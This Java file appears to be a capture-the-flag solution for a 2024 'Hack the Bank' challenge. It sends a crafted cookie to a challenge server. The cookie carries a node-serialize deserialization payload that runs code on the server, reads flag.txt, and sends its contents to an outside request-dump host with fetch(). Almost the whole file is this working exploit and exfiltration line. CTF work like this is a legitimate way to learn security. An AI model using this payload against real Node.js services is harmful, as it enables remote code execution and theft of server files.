package org.konstantinafonin.hackthebank.year2024.door8;

import org.konstantinafonin.hackthebank.year2024.common.HttpCalls;

import java.net.URLDecoder;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.util.Collections;
import java.util.Map;

public class Cookie {
    public static void main(String[] args) throws Exception {

        String json = "{\"username\":\"santa\",\"role\":\"_$$ND_FUNC$$_function(){fetch('https://httpdump.app/dumps/b6e36b3f-3c8f-47f5-afd7-c29ef9a6b643?request='+require('fs').readFileSync('flag.txt').toString());return'admin'}()\"}";

        String encoded = URLEncoder.encode(json, StandardCharsets.UTF_8);

        String response = HttpCalls.callEndpoint(
                //"https://httpdump.app/dumps/b6e36b3f-3c8f-47f5-afd7-c29ef9a6b643",
                "http://santasonion.norwayeast.azurecontainer.io:4269/admin",
                //"http://localhost:3000",
                "GET",
                Map.of(),
                Map.of("Cookie", "profile=" + encoded + ";session=" + encoded));

        System.out.println(encoded);
        System.out.println("response = " + response);

        System.out.println("URLDecoder.decode(\"_merry_christmas!%7D\") = " + URLDecoder.decode("_merry_christmas!%7D"));

    }
}
